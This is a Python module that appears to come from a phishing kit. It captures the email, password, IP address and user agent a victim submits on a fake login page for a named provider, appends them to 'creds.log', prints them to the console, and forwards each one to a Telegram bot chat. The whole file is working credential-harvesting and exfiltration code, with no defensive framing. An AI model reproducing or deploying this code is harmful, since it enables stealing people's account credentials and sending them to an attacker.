import datetime
import json
import os
import urllib.parse
import urllib.request

from config import TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID

LOG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "creds.log")

G, R, Y, D, X = "\033[92m", "\033[91m", "\033[93m", "\033[2m", "\033[0m"


def _client_ip(request):
    for h in ("CF-Connecting-IP", "True-Client-IP", "X-Real-IP"):
        v = request.headers.get(h)
        if v:
            return v.strip()
    fwd = request.headers.get("X-Forwarded-For", "")
    return fwd.split(",")[0].strip() or (request.remote_addr or "?")


def _telegram(text):
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
        return
    try:
        data = urllib.parse.urlencode(
            {"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "HTML"}
        ).encode()
        urllib.request.urlopen(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            data=data,
            timeout=8,
        )
    except Exception as exc:
        print(f"{Y}[!] telegram failed: {exc}{X}")


def log_credential(provider, email, password, attempt, request):
    ts = datetime.datetime.now().astimezone().isoformat(timespec="seconds")
    entry = {
        "time": ts,
        "site": provider,
        "email": email,
        "password": password,
        "attempt": attempt,
        "ip": _client_ip(request),
        "ua": request.headers.get("User-Agent", ""),
    }

    with open(LOG_FILE, "a", encoding="utf-8") as fh:
        fh.write(json.dumps(entry, ensure_ascii=False) + "\n")

    print()
    print(f"{D}{'─' * 54}{X}")
    print(f"{R}  [+] {ts}  site={provider}  attempt={attempt}{X}")
    print(f"      user : {G}{email}{X}")
    print(f"      pass : {G}{password}{X}")
    print(f"      ip   : {entry['ip']}")
    print(f"      ua   : {entry['ua'][:70]}")
    print(f"{D}{'─' * 54}{X}")

    _telegram(
        f"<b>🎣 {provider.upper()} #{attempt}</b>\n"
        f"<code>{email}</code>\n<code>{password}</code>\n"
        f"{entry['ip']}"
    )